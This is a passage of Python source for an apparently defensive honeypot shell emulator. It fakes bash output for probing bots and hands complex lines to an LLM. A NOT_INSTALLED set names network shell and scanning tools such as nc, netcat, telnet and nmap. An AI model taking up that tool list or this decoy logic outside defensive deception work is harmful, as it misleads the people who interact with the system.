    _PF_RE = re.compile(r"%([-0+ #]*)(\d*)(?:\.(\d+))?([sdiouxXc%])|\\(.)|([^%\\]+)|(.)", re.S)
    _PF_ESC = {"n": "\n", "t": "\t", "r": "\r", "\\": "\\", '"': '"', "'": "'"}

    @staticmethod
    def _arith(expr: str) -> int:
        """Evaluate a shell arithmetic expression (integers, + - * / %, parentheses)."""
        if len(expr) > 100 or "//" in expr or not re.fullmatch(r"[0-9+\-*/%() \t]+", expr):
            raise ValueError
        wrap = lambda v: (v + 2 ** 63) % 2 ** 64 - 2 ** 63          # bash uses 64-bit ints

        def ev(n):
            if isinstance(n, ast.Expression):
                return ev(n.body)
            if isinstance(n, ast.Constant) and type(n.value) is int:
                return n.value
            if isinstance(n, ast.UnaryOp) and isinstance(n.op, (ast.UAdd, ast.USub)):
                v = ev(n.operand)
                return wrap(-v if isinstance(n.op, ast.USub) else v)
            if isinstance(n, ast.BinOp):
                a, b = ev(n.left), ev(n.right)
                if isinstance(n.op, ast.Add):
                    return wrap(a + b)
                if isinstance(n.op, ast.Sub):
                    return wrap(a - b)
                if isinstance(n.op, ast.Mult):
                    return wrap(a * b)
                if isinstance(n.op, (ast.Div, ast.Mod)):
                    if b == 0:
                        raise ValueError
                    q = abs(a) // abs(b)                       # C-style: truncate toward zero
                    q = q if (a < 0) == (b < 0) else -q
                    return wrap(q if isinstance(n.op, ast.Div) else a - b * q)
            raise ValueError

        try:
            return ev(ast.parse(expr.strip(), mode="eval"))
        except (SyntaxError, RecursionError):
            raise ValueError

    def _expand(self, s):
        """Expand $$ and $((expr)) outside single quotes. None = can't do it safely."""
        out, i, sq = [], 0, False
        while i < len(s):
            ch = s[i]
            if ch == "'":
                sq = not sq
            elif not sq and s.startswith("$$", i):
                out.append(str(self._cur_pid))
                i += 2
                continue
            elif not sq and s.startswith("$((", i):
                depth, j = 0, i + 1
                while j < len(s):
                    if s[j] == "(":
                        depth += 1
                    elif s[j] == ")":
                        depth -= 1
                        if depth == 0:
                            break
                    j += 1
                if j >= len(s) or s[j - 1] != ")":
                    return None
                try:
                    out.append(str(self._arith(s[i + 3:j - 1])))
                except ValueError:
                    return None
                i = j + 1
                continue
            out.append(ch)
            i += 1
        return "".join(out)

    _SAFE_VAL = re.compile(r"[A-Za-z0-9_.:/@%+=,\-]*")

    def _expand_pos(self, s):
        """Expand $# $0..$9 and $* outside single quotes, at the moment a command runs
        (so `set -- a b; echo "$#"` sees the new values). None = can't do it safely."""
        out, i, sq = [], 0, False
        while i < len(s):
            ch = s[i]
            if ch == "'":
                sq = not sq
            elif not sq and ch == "$" and i + 1 < len(s) and (s[i + 1] in "#*" or s[i + 1].isdigit()):
                c = s[i + 1]
                if c == "#":
                    val = str(len(self.pos))
                elif c == "*":
                    val = " ".join(self.pos)
                elif c == "0":
                    val = self._arg0
                else:
                    k = int(c)
                    val = self.pos[k - 1] if k <= len(self.pos) else ""
                if not self._SAFE_VAL.fullmatch(val) and c != "*":
                    return None                    # odd characters: don't splice into the command line
                if c == "*" and not all(self._SAFE_VAL.fullmatch(p) for p in self.pos):
                    return None
                out.append(val)
                i += 2
                continue
            out.append(ch)
            i += 1
        return "".join(out)

    def c_set(self, a):
        """set -- a b c  sets the positional parameters; anything else goes to the LLM."""
        if not a or a[0] != "--":
            return None
        self.pos = list(a[1:])
        return ""

    def c_shift(self, a):
        n = 1
        if a:
            if len(a) > 1 or not a[0].isdigit():
                return None
            n = int(a[0])
        if n > len(self.pos):
            return "-bash: shift: shift count out of range"
        self.pos = self.pos[n:]
        return ""

    @staticmethod
    def _risky(line: str) -> bool:
        """True if the line uses shell features this layer can't mimic (-> ask the LLM)."""
        sq = dq = False
        i, n = 0, len(line)
        while i < n:
            ch = line[i]
            if sq:
                sq = ch != "'"
            elif ch == "'" and not dq:
                sq = True
            elif ch == '"':
                dq = not dq
            elif ch == "$" and i + 1 < n and (line[i + 1] in "#*" or line[i + 1].isdigit()):
                i += 1                       # $#  $*  $0..$9 are answered by _expand_pos
            elif ch in "$`":
                return True
            elif ch == "\\":
                if not (dq and i + 1 < n and line[i + 1] in "ntr\\\""):
                    return True
                i += 1
            elif not dq and ch in "()<{*?":
                return True
            elif not dq and ch == "&":
                if line[i:i + 2] != "&&":
                    return True
                i += 1
            i += 1
        return False

    @staticmethod
    def _pf_conv(flags, width, prec, conv, arg):
        if len(width) > 3 or (prec and len(prec) > 3):
            raise ValueError
        spec = "%" + flags + width + ("." + prec if prec else "")
        if conv in "sc":
            text = arg or ""
            return (spec + "s") % (text[:1] if conv == "c" else text)
        n = int(arg, 0) if arg else 0
        return (spec + {"i": "d", "u": "d"}.get(conv, conv)) % n

    def c_printf(self, a):
        if not a or a[0].startswith("-"):
            return None
        fmt, args = a[0], a[1:]
        toks = list(self._PF_RE.finditer(fmt))
        nconv = sum(1 for m in toks if m.group(4) not in (None, "%"))
        out, size, ai, passes = [], 0, 0, 0
        try:
            while True:                    # printf reuses the format while arguments remain
                for m in toks:
                    conv = m.group(4)
                    if conv == "%":
                        piece = "%"
                    elif conv is not None:
                        arg = args[ai] if ai < len(args) else None
                        ai += 1
                        piece = self._pf_conv(m.group(1), m.group(2), m.group(3), conv, arg)
                    elif m.group(5) is not None:
                        piece = self._PF_ESC[m.group(5)]
                    elif m.group(6) is not None:
                        piece = m.group(6)
                    else:
                        return None
                    size += len(piece)
                    if size > 65536:
                        return None
                    out.append(piece)
                passes += 1
                if not nconv or ai >= len(args) or passes >= 100:
                    break
        except (KeyError, ValueError, TypeError):
            return None
        text = "".join(out)
        # the caller adds the final newline, so drop printf's own trailing one
        return text[:-1] if text.endswith("\n") else text

    def c_sh(self, a):
        """sh -c '<script>' / bash -c '<script>': run the script through this same layer."""
        if len(a) < 2 or a[0] != "-c" or self._depth >= 3:
            return None
        saved_cwd, saved_pid = self.cwd, self._cur_pid
        saved_pos, saved_arg0 = self.pos, self._arg0
        self._depth += 1
        self._cur_pid = self.pid + random.randint(1, 9)       # a child shell has its own PID
        # sh -c 'script' name arg1 arg2 ...  ->  $0=name, $1=arg1, ...  (default $0 is "sh")
        self._arg0 = a[2] if len(a) > 2 else "sh"
        self.pos = list(a[3:])
        try:
            text = self.run(a[1])
        finally:
            self._depth -= 1
            self.cwd, self._cur_pid = saved_cwd, saved_pid     # cd inside sh -c doesn't leak out
            self.pos, self._arg0 = saved_pos, saved_arg0       # nor do set -- / $1 ...
        return text

    HANDLERS = {
        "pwd": "c_pwd", "whoami": "c_whoami", "hostname": "c_hostname", "id": "c_id",
        "uname": "c_uname", "ifconfig": "c_ifconfig", "ip": "c_ip", "cd": "c_cd",
        "touch": "c_touch", "mkdir": "c_mkdir", "rmdir": "c_rmdir", "rm": "c_rm",
        "ls": "c_ls", "cat": "c_cat", "echo": "c_echo", "wget": "c_wget", "curl": "c_curl",
        "history": "c_history", "which": "c_which", "env": "c_env", "printenv": "c_env",
        "ps": "c_ps", "head": "c_head", "tail": "c_tail", "grep": "c_grep",
        "printf": "c_printf", "sh": "c_sh", "bash": "c_sh", "set": "c_set", "shift": "c_shift",
        "uptime": "c_uptime", "free": "c_free", "nproc": "c_nproc", "lscpu": "c_lscpu", "df": "c_df",
        "who": "c_who", "w": "c_w", "crontab": "c_crontab", "lsb_release": "c_lsb_release",
        "chmod": "c_chmod", "busybox": "c_busybox", "sudo": "c_sudo", "ss": "c_ss", "netstat": "c_netstat",
        "date": "c_date", "hostnamectl": "c_hostnamectl", "last": "c_last", "lastlog": "c_lastlog",
    }
    FILTERS = {"grep", "head", "tail", "wc"}

    # --- line handling -----------------------------------------------------
    @staticmethod
    def _find_unquoted(s, targets):
        sq = dq = False
        i = 0
        while i < len(s):
            ch = s[i]
            if ch == "'" and not dq:
                sq = not sq
            elif ch == '"' and not sq:
                dq = not dq
            elif not sq and not dq:
                for t in targets:
                    if s[i:i + len(t)] == t:
                        return i
            i += 1
        return -1

    def _split_chain(self, line):
        segs, op, rest = [], "", line
        while True:
            i = self._find_unquoted(rest, ("&&", "||", ";"))
            if i == -1:
                segs.append((op, rest))
                return segs
            o = rest[i:i + 2] if rest[i:i + 2] in ("&&", "||") else ";"
            segs.append((op, rest[:i]))
            op, rest = o, rest[i + len(o):]

    def _split_pipe(self, seg):
        parts = []
        i = self._find_unquoted(seg, ("|",))
        while i != -1:
            parts.append(seg[:i]); seg = seg[i + 1:]
            i = self._find_unquoted(seg, ("|",))
        parts.append(seg)
        return parts

    def _strip_redirect(self, seg):
        i = self._find_unquoted(seg, (">>", ">"))
        if i == -1:
            return seg, None, False
        app = seg[i:i + 2] == ">>"
        tgt = (seg[i + 2:] if app else seg[i + 1:]).strip()
        return (seg[:i], tgt, app) if tgt else (seg, None, False)

    @staticmethod
    def _filter(cmd, args, text):
        if cmd == "grep":
            flags = [x for x in args if x.startswith("-")]
            rest = [x for x in args if not x.startswith("-")]
            if len(rest) != 1 or set("".join(f[1:] for f in flags)) - set("ivnc"):
                return None
            hits = HybridShell._grep_lines(text, rest[0], flags)
            if "c" in "".join(f[1:] for f in flags):
                return str(len(hits))
            return "\n".join(hits)
        if cmd in ("head", "tail"):
            n = 10
            for i, x in enumerate(args):
                if x == "-n" and i + 1 < len(args) and args[i + 1].isdigit():
                    n = int(args[i + 1])
                elif x.startswith("-") and x[1:].isdigit():
                    n = int(x[1:])
            ls = text.split("\n")
            return "\n".join(ls[:n] if cmd == "head" else ls[-n:])
        if cmd == "wc":
            ls = text.split("\n") if text else []
            if args == ["-l"]:
                return str(len(ls))
            return None
        return None

    # --- shell functions: `f() { body; }; f arg ...` (bot honeypot probes) --------
    _FUNC_DEF = re.compile(r"^\s*([A-Za-z_][A-Za-z0-9_]*)\s*\(\)\s*\{\s*([^{}]*?)\s*;?\s*\}\s*(?:;\s*(.*))?$", re.S)

    # Real commands that exist on a normal Debian box but are not emulated here: these still go
    # to the LLM. Anything NOT in this set and NOT handled is a typo / non-existent -> "not found".
    NOT_INSTALLED = frozenset("lsof nc ncat netcat telnet ftp tftp nmap tcpdump gcc cc make git ufw php ruby node npm pip pip3 yum dnf rpm strace screen tmux".split())   # real tools this fake box does not have
    KNOWN_CMDS = frozenset("""
    ls cat cp mv rm mkdir rmdir touch ln chmod chown chgrp find grep egrep fgrep sed awk gawk cut tr sort uniq wc
    head tail tee xargs echo printf cd pwd env export unset alias type command source exec exit logout true false
    test yes sleep wait kill killall pkill ps top htop free df du mount umount lsblk blkid fdisk uptime w who
    whoami id groups last lastlog dmesg journalctl systemctl service uname hostname hostnamectl date cal
    timedatectl nproc lscpu lspci lsusb lsmod modprobe sysctl ulimit ip ifconfig netstat ss route arp ping ping6
    traceroute tracepath dig nslookup host curl wget ssh scp sftp rsync iptables ip6tables nft apt apt-get
    apt-cache dpkg python python3 perl tar gzip gunzip zip unzip bzip2 xz base64 md5sum sha1sum sha256sum openssl
    bash sh dash zsh su sudo passwd useradd userdel usermod adduser addgroup visudo crontab at nohup vi vim nano
    less more man info which whereis locate file stat strings hexdump xxd od diff patch busybox lsb_release dd
    shred history set shift read printenv basename dirname readlink realpath mktemp ssh-keygen ssh-keyscan gpg
    tput stty reset clear tty
    """.split())

    def _is_bare_unknown(self, line):
        """True for a plain one-word-command line whose name is not a real command (typo)."""
        if any(c in line for c in ";|&$<>(){}`'\"\\*?!~="):
            return False
        parts = line.split()
        name = parts[0]
        return (re.fullmatch(r"[A-Za-z][A-Za-z0-9_.+-]*", name) is not None
                and name not in self.HANDLERS and name not in self.funcs
                and name not in self.KNOWN_CMDS)

    def _run_function(self, name, argstr):
        if self._depth >= 3:
            return None
        if "$" in argstr or "`" in argstr:
            return None
        try:
            args = shlex.split(argstr)
        except ValueError:
            return None
        saved_pos = self.pos
        self.pos = list(args)
        self._depth += 1
        try:
            return self.run(self.funcs[name])
        finally:
            self._depth -= 1
            self.pos = saved_pos

    def _try_functions(self, line):
        """Handle a function definition and/or a call. Returns (handled, text)."""
        m = self._FUNC_DEF.match(line)
        if m:
            name, body, rest = m.group(1), m.group(2), m.group(3)
            if name in self.HANDLERS or not body:
                return True, None
            had = self.funcs.get(name)
            self.funcs[name] = body
            if not rest or not rest.strip():
                return True, ""
            ok, text = self._try_functions(rest.strip())
            if not ok:
                text = self.run(rest.strip()) if self._depth < 3 else None
            if text is None:                       # the LLM takes the whole line; undo the definition
                if had is None:
                    self.funcs.pop(name, None)
                else:
                    self.funcs[name] = had
            return True, text
        parts = line.split(None, 1)
        if parts and parts[0] in self.funcs and not any(c in line for c in ";|&<>()`\n"):
            return True, self._run_function(parts[0], parts[1] if len(parts) > 1 else "")
        return False, None

    _REDIR_ERR = re.compile(r"\s+2>\s*(?:/dev/null|&1)(?=\s|$|[;&|])")
    _devnull: list = []
    _BIN_PREFIX = re.compile(r"^/(?:usr/)?s?bin/(?=[a-z_]+(?:\s|$))")

    @classmethod
    def _scrub(cls, line: str) -> str:
        """Drop `2>/dev/null` / `2>&1` and a leading /usr/bin/ on command names, outside quotes only."""
        out, buf, q = [], "", None
        def flush():
            nonlocal buf
            t = cls._REDIR_ERR.sub(lambda m: (cls._devnull.append(1), "")[1] if "null" in m.group(0) else "", buf)
            t = re.sub(r"(^|[;|]\s*|&&\s*|\|\|\s*)/(?:usr/)?s?bin/(?=[a-z_]+(?:\s|$))", r"\1", t)
            out.append(t)
            buf = ""
        for ch in line:
            if q:
                out.append(ch)
                if ch == q:
                    q = None
            elif ch in "'\"":
                flush()
                out.append(ch)
                q = ch
            else:
                buf += ch
        flush()
        return "".join(out).strip()

    def run(self, line: str):
        """Return output text ('' = silent success) or None to let the LLM handle it."""
        line = line.strip()
        if not line:
            return None
        HybridShell._devnull.clear()
        line = self._scrub(line)
        quiet_err = bool(HybridShell._devnull)      # `2>/dev/null` given: error text is not shown
        if not line:
            return None
        handled, ftext = self._try_functions(line)
        if handled:
            return ftext
        if self._is_bare_unknown(line):
            return f"-bash: {line.split()[0]}: command not found"
        if "$" in line:
            line = self._expand(line)          # $$ and $((...)) are answered here
            if line is None:
                return None
        if self._risky(line):
            return None
        segs = self._split_chain(line)
        # pre-check every command name before touching any state
        for _, raw in segs:
            seg, _t, _a = self._strip_redirect(raw.strip())
            stages = self._split_pipe(seg)
            try:
                first = shlex.split(stages[0])
                if not first or first[0] not in self.HANDLERS:
                    return None
                for st in stages[1:]:
                    p = shlex.split(st)
                    if not p or p[0] not in self.FILTERS:
                        return None
            except ValueError:
                return None
        outputs, failed = [], False
        saved_cwd, saved_pos = self.cwd, list(self.pos)
        for op, raw in segs:
            raw = raw.strip()
            if not raw:
                continue
            if (op == "&&" and failed) or (op == "||" and not failed):
                continue
            if "$" in raw:
                raw = self._expand_pos(raw)        # now, so an earlier `set --` is already in effect
                if raw is None or self._risky(raw):
                    self.cwd, self.pos = saved_cwd, saved_pos
                    return None
            seg, tgt, app = self._strip_redirect(raw)
            stages = self._split_pipe(seg.strip())
            parts = shlex.split(stages[0])
            text = getattr(self, self.HANDLERS[parts[0]])(parts[1:])
            if text is None:
                self.cwd = saved_cwd
                return None
            for st in stages[1:]:
                p = shlex.split(st)
                text = self._filter(p[0], p[1:], text)
                if text is None:
                    self.cwd = saved_cwd
                    return None
            failed = text.startswith(("-bash:", "cat:", "ls:", "rm:", "mkdir:", "touch:", "grep:", "head:", "tail:"))
            if tgt:
                p = self.resolve(tgt)
                if not self._parent_known(p) or self.kind(p) == "dir":
                    self.cwd = saved_cwd
                    return None
                self.mark(p, "file")
                self.files[p] = (self.files.get(p, "") + "\n" + text) if app and self.files.get(p) else text
                continue
            if text and not (quiet_err and failed):
                outputs.append(text)
        return "\n".join(outputs)

    @staticmethod
    def _only_safe_ops(line: str) -> bool:
        # '&&' is allowed; any other use of the flagged characters means "too complex"
        stripped = line.replace("&&", "")
        return not any(c in stripped for c in ("$", "`", "(", ")", "<", "{", "\\", "*", "?", "&"))
